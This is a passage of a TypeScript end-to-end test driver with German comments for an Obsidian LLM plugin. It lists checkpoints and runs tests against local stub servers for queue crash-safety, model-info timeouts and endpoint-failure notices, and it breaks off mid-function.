/** Laden ohne Fehler (Welle 30, Task registerView): zweimal nacheinander aus- und einschalten wirft nichts und meldet keinen Fehler in der Konsole. „Attempting to register an existing view type“ kam nur,
 *  wenn ein Aufrufer zwei Ladevorgänge überlappen ließ (Messung Welle 28, Dach c1064c5 behebt es im Treiber), nicht aus dem Plugin. */
const LADEN_PUNKT = "Laden: zweimal aus- und einschalten nacheinander wirft nichts und schreibt keinen Fehler in die Konsole (kein „existing view type“)";

const POPOUT_PUNKT = "Der Index-Ordner wird im Hauptfenster ausgeblendet, auch wenn beim Laden ein Pop-out aktiv ist";

  const PUNKT_TREU = "Umformulieren: zum Modell gehen nur Platzhalter, ein Ergebnis mit allen Links bleibt anwendbar";

  const PUNKT_SPERRE = "Umformulieren: ein Ergebnis, das einen Wikilink zerstört, sperrt Anwenden und nennt den Grund";

  const PUNKT_UMBRUCH = "Umformulieren: „Absatz-Umbrüche entfernen“ zieht den Absatz zusammen und lässt den Codeblock stehen";

  const W7I = {
    n1: "Anfrage-Abschnitt: klappt auf und zeigt Familie, Backend und die drei Modi, ohne die Zeile „Stufenwahl im Chat“",
    n2: "Anfrage-Abschnitt: eine Überschreibung setzen und zurücksetzen — der Abschnitt bleibt dabei offen",
    n3: "Chat: die Denk-Steuerung der Modellzeile schaltet mit dem Dropdown zwischen aus und an um (Symbol, Wert und gespeicherte Stufe stimmen überein)",
    n4: "Chat: die Stufenwahl ist ein Dropdown (kein Knopf) und speichert die gewählte Stufe",
    chat: "Gesendeter Body: der Chat (grounded) trägt die Modus-Temperatur 0,4",
    reformat: "Gesendeter Body: Umformatieren (transform) trägt die Modus-Temperatur 0,2 und ein Budget",
    smart: "Gesendeter Body: Smart Apply (structured) trägt die Modus-Temperatur 0,1 und das Plugin-Budget",
  };

/** Abbruchsicheres Schreiben, „keine Notiz offen“ und die Frist von `modelInfo` am echten Obsidian (Welle 48). Die Punkte laden das Plugin neu und stehen darum am Ende, vor dem Ladetest. */
const W48_PUNKTE = [
  "Warteliste: Abbruch nach dem Beiseitelegen (nur .prev) - eine neue Warteschlange lädt 3 Pfade",
  "Warteliste: Abbruch beim Schreiben (Ziel heil, .tmp abgeschnitten) - lädt 3 Pfade",
  "Warteliste: nur eine abgeschnittene .tmp - wird nicht geglaubt (0 Pfade)",
  "Warteliste: Kontrolle - ein Leser, der nur das Ziel kennt, sähe die Liste leer",
  "Warteliste: Plugin neu geladen mit nur .prev - Warteschlange nicht leer",
  "integrator.json: Plugin neu geladen mit nur .prev und abgeschnittener .tmp - Speicher unverändert",
  "integrator.json: Kontrolle - ein leerer Start sähe anders aus",
  "Umformatieren ohne offene Notiz zeigt den Hinweis",
  "Umformatieren: Kontrolle - mit offener Notiz und Markierung öffnet sich die Auswahl ohne Hinweis",
  "modelInfo: Endpunkt antwortet nie - endet binnen Frist mit null",
  "modelInfo: Kontrolle - ein antwortender Endpunkt liefert die Details sofort",
] as const;

/** Vorlagen-Befehle (Welle 50): „Vorlage annotieren“ (Stub statt Modell) und „Vorlage aus Notizen ableiten“ (ohne Modell). `--only vorlagen` fährt nur sie. */
const VORLAGEN_PUNKTE = [
  "Vorlage annotieren: die Vorschau zeigt Hinweise, vor „Anwenden“ ist die Datei unverändert",
  "Vorlage annotieren: „Anwenden“ ergänzt %%-Hinweis je Überschrift und # Kommentar je Eigenschaft, jede Originalzeile bleibt",
  "Vorlage annotieren: „Rückgängig“ stellt die Datei byte-genau wieder her",
  "Vorlage annotieren: Kontrolle - eine Notiz außerhalb des Vorlagen-Ordners bekommt einen Hinweis statt der Vorschau",
  "Vorlage ableiten: Vorschau aus drei Notizen desselben Typs, ohne Anfrage an ein Modell",
  "Vorlage ableiten: „Anwenden“ legt die Vorlage im Vorlagen-Ordner an, die Quellnotizen bleiben",
] as const;

/** Ausfallmeldung und Markieren in der Seitenleiste (Welle 50); beide gegen eigene Stubs, `--only meldung`. */
const MELDUNG_PUNKTE = [
  "Ausfall des Endpunkts: antwortet sein Server nicht, nennt die Meldung die Adresse; mit endpointNotices aus erscheint keine",
  "Seitenleiste: der Antworttext im Chat ist markierbar (userSelect „text“)",
] as const;

/** Was Smart Apply und Umformatieren in eine Notiz schreiben (Welle 50): Stub statt Modell, echtes Fenster, echtes Schreiben. `--only eigenschaften` fährt nur sie. `SMOKE_VORSCHLAG` ersetzt den vorgeschlagenen Titel. */
const EIGENSCHAFTEN_PUNKTE = [
  "Smart Apply, Eigenschaften: Verschachteltes, Mehrzeiliges, Listen und Kommentare stehen nach dem Anwenden Zeile für Zeile da, und Obsidian liest dieselben Werte",
  "Smart Apply, Eigenschaften: die Feldliste nennt sichtbar genau das geänderte Feld",
  "Smart Apply, Eigenschaften: „Rückgängig“ stellt die Notiz byte-genau wieder her",
  "Smart Apply, Eigenschaften: im Modus Additiv steht ein Vorschlag für ein leeres Feld sichtbar mit Kästchen, abgewählt wird er nicht geschrieben",
  "Smart Apply, Eigenschaften: ginge eine verloren, ist Anwenden gesperrt, der Grund nennt sie, und die Notiz bleibt",
  "Smart Apply, Codeblöcke: Codeblöcke mit Leerzeilen und Zeilen „# …“ stehen nach dem Anwenden Zeichen für Zeichen da, auch im Listenpunkt",
  "Smart Apply, Eigenschaften: das Kästchen am Vorschlag ist in der Seitenleiste ganz zu sehen und zu treffen, in jeder Breite neben seiner Einschätzung",
  "Umformatieren: nach „Anwenden“ steht Zeichen für Zeichen in der Notiz, was die Vorschau zeigte",
  "Umformatieren: in der Leseansicht steht die Antwort als Text, und der eigene Codeblock daneben zeigt, was er vorher zeigte",
] as const;

/** Der Index eines anderen Geräts liegt schon auf der Platte und ist hier noch nicht geladen (Welle 50). `--only geraete`. */
const GERAETE_PUNKTE = [
  "Index eines anderen Geräts: Kontrolle - vor jeder Probe liegt der fremde Stand auf der Platte, und dieses Gerät hält seinen eigenen im Speicher",
  "Index eines anderen Geräts: schreibt dieses Gerät, bevor es ihn geladen hat, stehen danach die Zeilen beider in index.bin",
  "Index eines anderen Geräts: die hier gelöschte Notiz kommt dabei nicht zurück",
  "Index eines anderen Geräts: beim Laden bleiben die eigenen Zeilen, und die fremden kommen dazu",
] as const;

/** Welche Vorlage „Anwenden“ gleich nach einem Notizwechsel nimmt (Welle 50): Stub statt Modell, gemessen an der gesendeten Anfrage. `--only vorlagenwahl`. */
const VORLAGENWAHL_PUNKTE = [
  "Smart Apply, Notizwechsel: Kontrolle - beim Klick ist die neue Notiz offen, die Liste steht noch auf der Vorlage der vorigen, und die Anfrage geht hinaus",
  "Smart Apply, Notizwechsel: „Anwenden“ gleich nach dem Wechsel nimmt die Vorlage der offenen Notiz",
] as const;

/** Soll-Liste aller Prüfpunkte (der Nenner der Bilanz): ein Name, der hier fehlt, lässt `createBilanz` werfen; ein
 *  Punkt, der nie aufgezeichnet wird, zählt als „nichts gemessen“. */
/** Die übrigen Punkte lesen die flach gelegten Seiten (`openSettings`); dieser eine fährt die Übersicht, wie der Nutzer sie sieht. */
const UNTERSEITE_PUNKT = "Einstellungs-Übersicht: die Unterseite „Verbindung“ öffnet sich über die Oberfläche und zeigt ihre Zeilen, zurück führt zur Übersicht";

const PUNKTE = [
  START_PUNKT,
  "Plugin-API hängt am Plugin-Objekt und nennt ihre Version",
  "Fläche trägt mindestens status/search/related/proposeLinks/applyLink und tools/executeTool, keine Interna",
  "tools() liefert search und related als Definitionen, executeTool() antwortet als Wert",
  "Der Anbieter besteht den Wirts-Guard des Kits (version, tools, executeTool)",
  "status() ist synchron und meldet einen Index",
  "Keine Alt-Schlüssel des globalen Modells und der Sampling-Regler in den Einstellungen",
  "related() liefert Treffer für eine indexierte Notiz",
  "Rückgaben überstehen die Renderer-Grenze (JSON-tauglich)",
  "search() liefert semantische Treffer",
  "Notizen finden sich ueber ihren eigenen Wortlaut",
  "Hub rendert die Kit-Grammatik",
  "Tab-Leiste ist eine ARIA-Tabliste",
  "Genau ein Tab ist als ausgewaehlt gemeldet",
  "Roving tabindex: nur der aktive Tab ist tabbar",
  "Jeder Tab zeigt auf ein existierendes Panel",
  "Tab-Leiste bleibt bei schmaler Sidebar einzeilig, der Rest liegt hinter dem Menü-Knopf",
  "Kein Tab rutscht aus der Leiste heraus",
  "Ein über das Menü gewählter Tab rückt in die Zeile und bleibt sichtbar",
  "Hilfe-Zeile ist die erste Zeile im Einstellungs-Tab",
  "Endpunkt-Zeilen gefunden",
  "Zeile 1 trägt keinen Prioritäts-Knopf",
  "Zeile 2 trägt den Prioritäts-Knopf",
  `Icon "${PRIORITY_ICON}" rendert tatsächlich ein SVG`,
  "Embedding: genau eine Zeile als aktiv markiert (keine, wenn nichts erreichbar ist)",
  "Chat: genau eine Zeile als aktiv markiert (keine, wenn nichts erreichbar ist)",
  "Alle Zustandstexte sind bekannte Formulierungen",
  "Alle Proben abgeschlossen",
  DIAGNOSE_TITEL_PUNKT,
  "Zustandszeile bricht auf volle Breite um",
  "Zustandszeile steht unter den Feldern",
  "Warn-/Schlüssel-Icons bleiben in der Feldzeile",
  "Klick setzt die Zeile an die Spitze",
  "Die nach oben geholte Zeile meldet danach ihren Zustand",
  "Die nach oben geholte Zeile trägt keinen Prioritäts-Knopf mehr",
  "Rolle folgt dem Zeilen-Modell ohne Tab-Neuaufbau",
  "Die Zeile, die nur die Suche bedient, heißt „für Suche genutzt“ statt „übersprungen“ und gilt nicht als aktiv",
  "Kein liegen gebliebener llm-lab-Stub aus einem abgebrochenen Lauf",
  "Gesperrter Anwenden-Knopf ist sichtbar gesperrt (nicht nur per Klasse)",
  "Defekter Container heilt sich ohne Endpunkt aus dem Backup",
  "Die Heilung meldet sich, statt still einen aelteren Stand zu benutzen",
  HEAL_ALT_PUNKT,
  ...LAB_PRUEFPUNKTE,
  ...INTEGRATOR_PRUEFPUNKTE,
  ...MGR_PUNKTE,
  MGR_INDEX_PUNKT,
  ...W15_PUNKTE,
  ...W16_PUNKTE,
  MCP_TOKEN_PUNKT,
  CHAT_MD_PUNKT,
  LINKSCHUTZ_PUNKT,
  CHAT_GEMMA_PUNKT,
  ...Object.values(W26_PUNKTE),
  ...Object.values(W29_PUNKTE),
  ...Object.values(PFLICHT_PUNKTE),
  EMBED_ZAEHLER_PUNKT,
  REFORMAT_PRESET_PUNKT,
  ...PAUSE_PUNKTE,
  POPOUT_PUNKT,
  LADEN_PUNKT,
  ...W48_PUNKTE,
  HUB_ORT_PUNKT,
  UNTERSEITE_PUNKT,
  HUB_ZUSTAND_PUNKT,
  SUCH_ZUSTAND_PUNKT,
  TAUSCH_PUNKT,
  NEU_SAEEN_PUNKT,
  TOTE_ZEILEN_PUNKT,
  PUNKT_TREU,
  PUNKT_SPERRE,
  PUNKT_UMBRUCH,
  ...Object.values(W7I),
  ...Object.values(STREAM_PUNKTE),
  ...Object.values(W27_PUNKTE),
  ...Object.values(W50_PUNKTE),
  ...Object.values(W28_PUNKTE),
  ...VORLAGEN_PUNKTE,
  ...MELDUNG_PUNKTE,
  ...EIGENSCHAFTEN_PUNKTE,
  ...GERAETE_PUNKTE,
  ...VORLAGENWAHL_PUNKTE,
  ...EINSTELLUNGSDATEI_PUNKTE,
] as const;

// --- Prüfpunkte -------------------------------------------------------------


interface HubProbe {
  present: boolean;
  tablist?: string | null;
  count?: number;
  selected?: number;
  focusable?: number;
  controls?: boolean;
}
/** `let`, weil `--only` die Soll-Liste auf die gewählte Teilmenge verkleinert (README § Bilanz, Welle-19-Lehre 2). */
let bilanz: Bilanz = createBilanz({ punkte: PUNKTE });

/** Teilläufe, für die zusätzlich die Stub-Lage des vollen Laufs gilt (ihr eigener Stub antwortet nur dem Chat). */
const MIT_STUB_LAGE = ["vorlagen", "eigenschaften", "geraete", "vorlagenwahl", "heilung"] as const;
/** Sektionen, die `--only` einzeln wählbar macht: sie laufen gegen eigene Fake-Server auf der Node-Seite und
 *  schicken nichts an die Fixture-Endpunkte (:1234/:11434); `einstellungsdatei` fragt dort höchstens die Modell-Liste ab. Alles andere ist der Rest (ohne `--only`). */
const NUR_SEKTIONEN = { w15: W15_PUNKTE, w16: W16_PUNKTE, vorlagen: VORLAGEN_PUNKTE, eigenschaften: EIGENSCHAFTEN_PUNKTE, meldung: MELDUNG_PUNKTE, geraete: GERAETE_PUNKTE, vorlagenwahl: VORLAGENWAHL_PUNKTE, einstellungsdatei: EINSTELLUNGSDATEI_PUNKTE, heilung: Object.values(W50_PUNKTE) } as const;
type NurSektion = keyof typeof NUR_SEKTIONEN;

type StubHandle = Awaited<ReturnType<typeof startLlmStub>>;

/** Sicht der Einstellungen auf den Manager: die ZEILE des Bausteins (Name „Endpoints come from the LLM Endpoint Manager“) und
 *  die Zahl lokaler Endpunkt-Zeilen. Nicht der Produktname im Seitentext: der Request-Abschnitt nennt den Manager seit
 *  obsidian-kit 0.59.0 immer im Hinweis, auch ohne Manager (Befund ln-w20, neurovim R5-3) — eine Textsuche über den Body
 *  meldete damit „managed“ in jeder Lage. */
async function liesManagerSicht(main: Cdp, port: number, vault: string): Promise<{ baustein: boolean; rows: number } | null> {
  await schliesseEinstellungen(main);
  await openSettings(main);
  const sicht = await attachTo("settings", port, vault);
  if (!sicht) { await schliesseEinstellungen(main); return null; }
  try {
    return await sicht.evaluate<{ baustein: boolean; rows: number }>(`
      return {
        baustein: [...document.querySelectorAll(".setting-item-name")].some((e) => /come from the LLM Endpoint Manager|kommen vom LLM Endpoint Manager/.test(e.textContent ?? "")),
        rows: document.querySelectorAll(".okit-ep-row").length,
      };
    `);
  } finally {
    sicht.close();
    await schliesseEinstellungen(main);
  }
}
/** `--only w15,w16` → Menge der Sektionen; `null` ohne Flag (voller Lauf). Unbekannte Namen brechen ab. */
function parseNur(roh: string | undefined): Set<NurSektion> | null {
  if (roh === undefined) return null;
  const namen = roh.split(",").map((n) => n.trim().toLowerCase()).filter(Boolean);
  const ok = namen.filter((n): n is NurSektion => n in NUR_SEKTIONEN);
  if (namen.length === 0 || ok.length !== namen.length) {
    throw new Error(`--only erwartet ${Object.keys(NUR_SEKTIONEN).join(" und/oder ")} (kommagetrennt), bekam ${JSON.stringify(roh)}.`);
  }
  return new Set(ok);
}

function record(name: string, passed: boolean, detail: string): void {
  bilanz.record(name as (typeof PUNKTE)[number], passed, detail);
}

/** Der Gegenstand des Punkts wurde nicht erreicht (Vorbedingung oder Konfiguration fehlt) — „nichts gemessen“,
 *  nie grün, Exit 1. Der zweite Parameter nennt den GRUND: ein Eintrag ohne Grund ist von einem vergessenen
 *  Prüfpunkt nicht zu unterscheiden. (Bis 2026-10-12 hieß das `skipped`; der Treiber führte die Konfigurationsfälle
 *  als „übersprungen“, obwohl nichts gemessen war. Übersprungen im Sinn von CORE-TEST-19 — „in dieser Lage nicht
 *  anwendbar“ — gibt es hier keinen Fall: der vorgesehene Ort ist der Staging-Vault mit Fixture.) */
function unmeasured(name: string, reason: string): void {
  bilanz.unmeasured(name as (typeof PUNKTE)[number], reason);
}

/** In dieser Lage nicht anwendbar (CORE-TEST-19) — mit Grund; kein „nichts gemessen“, weil der Gegenstand fehlt. */
function skipped(name: string, reason: string): void {
  bilanz.skipped(name as (typeof PUNKTE)[number], reason);
}

/** Die Bilanz-Hülle der Brücken-Bausteine (`pflichtpunkte.ts`): record, unmeasured und skipped (für `optOutPflicht`). */
const pflichtBilanz: PflichtOptOutBilanz = { record: (n, ok, d) => record(n, ok, d ?? ""), unmeasured: (n, g) => unmeasured(n, g), skipped: (n, g) => skipped(n, g) };

/** Liest die sichtbaren Endpunkt-Zeilen der zuletzt geöffneten Einstellungs-Seite. */
const READ_ROWS = `
  const rows = [...document.querySelectorAll(".okit-ep-row")];
  // Es gibt ZWEI Listen (Embedding und Chat) im selben Tab, jede mit ihrem eigenen aktiven
  // Endpunkt. Global zu zählen ergäbe zwei "aktiv" und sähe wie ein Bug aus, der keiner ist.
  // Der gemeinsame Eltern-Container trennt sie zuverlässig.
  const parents = [];
  const listIndexOf = (row) => {
    const p = row.parentElement;
    let idx = parents.indexOf(p);
    if (idx === -1) { parents.push(p); idx = parents.length - 1; }
    return idx;
  };
  return rows.map((row, i) => {
    const listIndex = listIndexOf(row);
    const state = row.querySelector(".okit-ep-state");
    const url = row.querySelector('input[type="text"]');
    const buttons = [...row.querySelectorAll(".extra-setting-button, .clickable-icon")];
    return {
      index: i,
      listIndex,
      url: url ? url.value : "",
      state: state ? state.textContent : null,
      stateWidthRatio: state && row.querySelector(".setting-item-control")
        ? Math.round(100 * state.getBoundingClientRect().width /
            row.querySelector(".setting-item-control").getBoundingClientRect().width)
        : null,
      stateTopBelowFields: state && url
        ? state.getBoundingClientRect().top >= url.getBoundingClientRect().bottom - 1
        : null,
      buttonCount: buttons.length,
      modelValue: (() => { const sel = row.querySelector("select"); return sel ? sel.value : null; })(),
      hasPriorityButton: !!row.querySelector('svg[class*="arrow-up-to-line"], svg[class*="chevrons-up"]'),
      priorityIconClass: (() => {
        const svg = row.querySelector('svg[class*="arrow-up-to-line"], svg[class*="chevrons-up"]');
        return svg ? (svg.getAttribute("class") || "") : null;
      })(),
      buttonIcons: buttons.map(b => {
        const svg = b.querySelector("svg");
        return svg ? (svg.getAttribute("class") || "").replace("svg-icon ", "") : "(leer)";
      }),
      warnIconBelowState: (() => {
        const warn = row.querySelector(".okit-ep-warn, .okit-ep-thirdparty");
        if (!warn || !state) return null;
        return warn.getBoundingClientRect().top >= state.getBoundingClientRect().bottom - 1;
      })(),
    };
  });
`;

interface Row {
  index: number; listIndex: number; url: string; state: string | null;
  hasPriorityButton: boolean; priorityIconClass: string | null; modelValue: string | null;
  stateWidthRatio: number | null; stateTopBelowFields: boolean | null;
  buttonCount: number; buttonIcons: string[]; warnIconBelowState: boolean | null;
}

interface ApiProbe {
  present: boolean;
  apiVersion?: number;
  keys?: string[];
  providerVersion?: unknown;
  status?: { apiVersion: number; indexed: boolean; noteCount: number };
  statusIsSync?: boolean;
  related?: { ok: boolean; reason?: string; hits?: { path: string; score: number }[] } | null;
  relatedPath?: string | null;
  search?: { ok: boolean; reason?: string; hits?: { path: string; score: number }[] };
  serialisable?: boolean;
  tools?: { name: string; description?: string; writes?: boolean; parameters?: { type?: string } }[] | null;
  toolExec?: { ok: boolean } | null;
  toolBad?: unknown;
}

interface SelfFindProbe {
  present: boolean;
  offline: boolean;
  tried: { path: string; rank: number; top: string | null }[];
}

/** Muss im HAUPTfenster laufen — nur dort existiert `app`. */
/** Endpunkt, der die Modellliste beantwortet (sonst gälte er als tot), aber die Modelldetails nie. */
function hoertNieAuf(): Promise<{ url: string; server: Server; verbindungen: () => number }> {
  let n = 0;
  const server = createServer((req, res) => {
    if (req.url?.startsWith("/v1/models")) { res.setHeader("content-type", "application/json"); res.end(JSON.stringify({ data: [{ id: "w48-modell" }] })); }
    else n++;
  });
  return new Promise((ok) => server.listen(0, "127.0.0.1", () => ok({ url: `http://127.0.0.1:${(server.address() as AddressInfo).port}`, server, verbindungen: () => n })));
}
function antwortetMitDetails(): Promise<{ url: string; server: Server }> {
  const server = createServer((req, res) => {
    res.setHeader("content-type", "application/json");
    if (req.url?.startsWith("/api/v0/models")) res.end(JSON.stringify({ data: [{ id: "w48-modell", type: "llm", arch: "qwen3", max_context_length: 40960, loaded_context_length: 8192, state: "loaded" }] }));
    else if (req.url?.startsWith("/v1/models")) res.end(JSON.stringify({ data: [{ id: "w48-modell" }] }));
    else { res.statusCode = 404; res.end("{}"); }
  });
  return new Promise((ok) => server.listen(0, "127.0.0.1", () => ok({ url: `http://127.0.0.1:${(server.address() as AddressInfo).port}`, server })));
}

async function messeW48(main: Cdp): Promise<void> {
  const [pA, pB, pC, pNaiv, pReload, iReload, iKontrolle, noNote, noNoteKontrolle, mi, miKontrolle] = W48_PUNKTE;
  const P = JSON.stringify(PLUGIN_ID);
  const hang = await hoertNieAuf();
  const ok = await antwortetMitDetails();
  // Pausiert, damit das neu geladene Plugin die eingelegte Warteschlange nicht sofort einbettet und leert.
  const gesichert = await main.evaluate<{ chat: string; paused: boolean; pf: string; pendingText: string | null; inf: string; integr: string | null }>(`
    const p = app.plugins.plugins[${P}]; const a = app.vault.adapter;
    const pf = p.pendingQueue.file; const inf = ((p.manifest.dir || (app.vault.configDir + "/plugins/" + p.manifest.id)) + "/integrator.json");
    const paused = p.embeddingPaused(); p.setEmbeddingPaused(true);
    return { chat: JSON.stringify(p.settings.chatEndpoints), paused, pf, inf,
      pendingText: (await a.exists(pf)) ? await a.read(pf) : null, integr: (await a.exists(inf)) ? await a.read(inf) : null };`);
  try {
    const b9 = await main.evaluate<{ a: number; b: number; c: number; naiv: number; dateien: string[] }>(`
      const p = app.plugins.plugins[${P}]; const a = app.vault.adapter; const dir = "_w48scratch";
      const PQ = p.pendingQueue.constructor; const datei = dir + "/pending.json";
      const sauber = async () => { for (const f of ["pending.json", "pending.json.tmp", "pending.json.prev"]) if (await a.exists(dir + "/" + f)) await a.remove(dir + "/" + f); };
      if (!(await a.exists(dir))) await a.mkdir(dir);
      await sauber();
      const q = new PQ(a, datei); await q.addMany(["n/eins.md", "n/zwei.md", "n/drei.md"]);
      const dateien = (await a.list(dir)).files;
      const voll = await a.read(dir + "/pending.json");
      await a.rename(dir + "/pending.json", dir + "/pending.json.prev");
      await a.write(dir + "/pending.json.tmp", voll.slice(0, 9));
      const naiv = (await a.exists(dir + "/pending.json")) ? 3 : 0;
      const qa = new PQ(a, datei); await qa.load();
      await sauber(); await a.write(dir + "/pending.json", voll); await a.write(dir + "/pending.json.tmp", voll.slice(0, 9));
      const qb = new PQ(a, datei); await qb.load();
      await sauber(); await a.write(dir + "/pending.json.tmp", voll.slice(0, 9));
      const qc = new PQ(a, datei); await qc.load();
      await sauber(); try { await a.rmdir(dir, false); } catch {}
      return { a: qa.size, b: qb.size, c: qc.size, naiv, dateien };`);
    record(pA, b9.a === 3, `geladen ${b9.a} (Soll 3); Dateien nach dem Schreiben: ${b9.dateien.join(", ")}`);
    record(pB, b9.b === 3, `geladen ${b9.b} (Soll 3)`);
    record(pC, b9.c === 0, `geladen ${b9.c} (Soll 0)`);
    record(pNaiv, b9.naiv === 0, `Leser nur mit Ziel: ${b9.naiv} Pfade im Zustand nach dem Beiseitelegen (Soll 0)`);

    const vor = await main.evaluate<string>(`
      const p = app.plugins.plugins[${P}]; const a = app.vault.adapter;
      p.embedAfterQuiet?.cancel?.();
      p.pendingQueue.drain(); await p.pendingQueue.addMany(["Notes/Atomic notes.md", "Notes/Zettelkasten.md", "Notes/Evergreen notes.md"]);
      p.integratorStore.resolve("W48/probe.md", "W48/ziel-probe.md", "rejected");
      await p.saveIntegratorStore();
      const soll = p.integratorStore.serialize();
      for (const f of [${JSON.stringify(gesichert.pf)}, ${JSON.stringify(gesichert.inf)}]) { const t = await a.read(f); await a.rename(f, f + ".prev"); await a.write(f + ".tmp", t.slice(0, 7)); }
      return soll;`);
    await main.evaluate(`await app.plugins.disablePlugin(${P}); await new Promise(r => setTimeout(r, 500)); await app.plugins.enablePlugin(${P}); return true;`);
    const nach = await pollUntil<{ size: number; store: string }>(main, `
      const p = app.plugins.plugins[${P}];
      if (!p || !p.pendingQueue || !p.integratorStore || p.pendingQueue.size === 0) return null;
      return { size: p.pendingQueue.size, store: p.integratorStore.serialize() };`, 30_000, 300);
    if (!nach) for (const n of [pReload, iReload, iKontrolle]) unmeasured(n, "nach dem Neuladen blieb die Warteschlange 30 s leer oder das Plugin fehlt");
    else {
      record(pReload, nach.size >= 3, `Warteschlange nach dem Neuladen: ${nach.size} (Soll >= 3)`);
      record(iReload, nach.store === vor && nach.store.includes("W48/ziel-probe.md"), `Speicher gleich vorher: ${nach.store === vor}, trägt die Probe: ${nach.store.includes("W48/ziel-probe.md")}`);
      const leer = await main.evaluate<string>(`const S = app.plugins.plugins[${P}].integratorStore.constructor; return new S().serialize();`);
      record(iKontrolle, leer !== "" && leer !== vor, `leerer Start sähe so aus: ${leer.slice(0, 60)}`);
    }

    const ohne = await main.evaluate<{ hinweis: string }>(`
      const p = app.plugins.plugins[${P}];
      for (const t of ["markdown", "empty"]) app.workspace.detachLeavesOfType(t);
      document.querySelectorAll(".notice").forEach(n => n.remove());
      app.commands.executeCommandById(${P} + ":reformat-selection");
      await new Promise(r => setTimeout(r, 700));
      return { hinweis: [...document.querySelectorAll(".notice")].map(n => n.textContent).join(" | ") };`);
    const HINWEISE = [EN["reformat.noEditor"], DE["reformat.noEditor"]];
    record(noNote, HINWEISE.some((h) => ohne.hinweis.includes(h)), `Hinweis ${JSON.stringify(ohne.hinweis)}`);
    const mit = await main.evaluate<{ hinweis: string; modal: boolean }>(`
      document.querySelectorAll(".notice").forEach(n => n.remove());
      const f = app.vault.getAbstractFileByPath("Notes/Atomic notes.md");
      await app.workspace.getLeaf(false).openFile(f, { state: { mode: "source" } });
      await new Promise(r => setTimeout(r, 600));
      const ed = app.workspace.activeEditor?.editor; ed.focus(); ed.setSelection({ line: 0, ch: 0 }, { line: 0, ch: 5 });
      await new Promise(r => setTimeout(r, 300));
      app.commands.executeCommandById(${P} + ":reformat-selection");
      await new Promise(r => setTimeout(r, 900));
      const hinweis = [...document.querySelectorAll(".notice")].map(n => n.textContent).join(" | ");
      const modal = !!document.querySelector(".modal-container, .prompt");
      document.dispatchEvent(new KeyboardEvent("keydown", { key: "Escape", bubbles: true }));
      await new Promise(r => setTimeout(r, 300));
      app.workspace.detachLeavesOfType("markdown");
      return { hinweis, modal };`);
    record(noNoteKontrolle, mit.modal && !HINWEISE.some((h) => mit.hinweis.includes(h)), `Hinweis ${JSON.stringify(mit.hinweis)}, Auswahlfenster offen ${mit.modal}`);

    const frage = (url: string): Promise<{ ms: number; wert: unknown }> => main.evaluate<{ ms: number; wert: unknown }>(`
      const p = app.plugins.plugins[${P}];
      // Die Verbindung merkt sich den aufgelösten Endpunkt: nach dem Wechsel der Liste neu auflösen lassen.
      p.settings.chatEndpoints = [{ url: ${JSON.stringify(url)}, model: "w48-modell" }]; p.llm.invalidate(); await p.llm.resolve();
      const t0 = performance.now(); let wert;
      try { wert = await p.chatClient.modelInfo("w48-modell"); } catch (e) { wert = "WURF " + e; }
      return { ms: Math.round(performance.now() - t0), wert };`);
    const tot = await frage(hang.url);
    record(mi, tot.wert === null && tot.ms >= 3000 && tot.ms <= 7000 && hang.verbindungen() >= 1, `modelInfo ${JSON.stringify(tot.wert)} nach ${tot.ms} ms (Soll null, 3000 bis 7000 ms; Dummy sah ${hang.verbindungen()} Anfrage(n))`);
    const gut = await frage(ok.url);
    record(miKontrolle, gut.wert !== null && typeof gut.wert === "object" && gut.ms < 2000, `modelInfo ${JSON.stringify(gut.wert)} nach ${gut.ms} ms`);
  } finally {
    hang.server.closeAllConnections(); hang.server.close(); ok.server.close();
    await main.evaluate(`
      const p = app.plugins.plugins[${P}]; const a = app.vault.adapter; const g = ${JSON.stringify(gesichert)};
      p.settings.chatEndpoints = JSON.parse(g.chat); p.llm.invalidate();
      for (const f of [g.pf, g.inf]) for (const s of ["", ".tmp", ".prev"]) if (await a.exists(f + s)) await a.remove(f + s);
      if (g.pendingText !== null) await a.write(g.pf, g.pendingText);
      if (g.integr !== null) await a.write(g.inf, g.integr);
      p.pendingQueue.drain(); await p.pendingQueue.load();
      p.setEmbeddingPaused(g.paused);
      return true;`).catch((e) => console.log(`  ! Zurückschreiben nach den Welle-48-Punkten: ${String(e)}`));
  }
}

/** Welle 50. Der tote Port ist der eines eben beendeten Stubs. Die lokalen Listen zeigen für den ganzen Abschnitt auf einen lebenden Stub, damit nichts an die Fixture-Endpunkte geht;
 *  zurückgeschrieben wird ohne neue Auflösung. */
async function messeMeldung(main: Cdp): Promise<void> {
  const [ENDPUNKT, MARKIEREN] = MELDUNG_PUNKTE;
  const P = JSON.stringify(PLUGIN_ID);
  const MGR = "llm-endpoint-manager";
  const stub = await startLlmStub({ models: ["fake-model", "w50-emb"], embeddings: { vektor: [0.1, 0.2, 0.3] }, antwort: () => "Probe-Antwort zum Markieren." });
  // Zwei verschiedene tote Adressen: das Plugin meldet denselben Ausfall nur einmal, die Gegenprobe braucht darum eine neue.
  const toterStub = async (): Promise<{ url: string; host: string }> => {
    const s = await startLlmStub({ models: ["w50-emb"] });
    const tot = { url: s.url, host: new URL(s.url).host };
    await s.stop();
    return tot;
  };
  const gesichert = await main.evaluate<Record<string, unknown>>(`
    const s = app.plugins.plugins[${P}].settings;
    return JSON.parse(JSON.stringify({ embeddingEndpoints: s.embeddingEndpoints, chatEndpoints: s.chatEndpoints, embeddingChoice: s.embeddingChoice ?? null, chatChoice: s.chatChoice ?? null, endpointNotices: s.endpointNotices ?? null }));`);
  const manager = (url: string): Parameters<typeof installFakeManager>[1] => ({
    pluginId: MGR,
    endpunkte: [
      { id: "w50-chat", label: "w50-chat", url: stub.url, models: ["fake-model"], defaultModel: "fake-model", capabilities: ["chat"], configModel: "default" },
      { id: "w50-embedding", label: "w50-embedding", url, models: ["w50-emb"], defaultModel: "w50-emb", capabilities: ["embedding"], configModel: "default" },
    ],
  });
  try {
    await main.evaluate(`
      const p = app.plugins.plugins[${P}];
      p.settings.embeddingEndpoints = [{ url: ${JSON.stringify(stub.url)}, model: "w50-emb" }];
      p.settings.chatEndpoints = [{ url: ${JSON.stringify(stub.url)}, model: "fake-model" }];
      p.settings.embeddingChoice = {}; p.settings.chatChoice = {};
      return true;`);

    try {
      // Auflösen mit dem Manager auf dem toten Port; die Meldungen davor sind weg.
      const ausfall = async (url: string, meldungen: boolean): Promise<string | null> => {
        await entferneFakeManager(main, { pluginId: MGR });
        await main.evaluate(`app.plugins.plugins[${P}].settings.endpointNotices = ${String(meldungen)}; return true;`);
        await clearNotices(main);
        const r = await installFakeManager(main, manager(url));
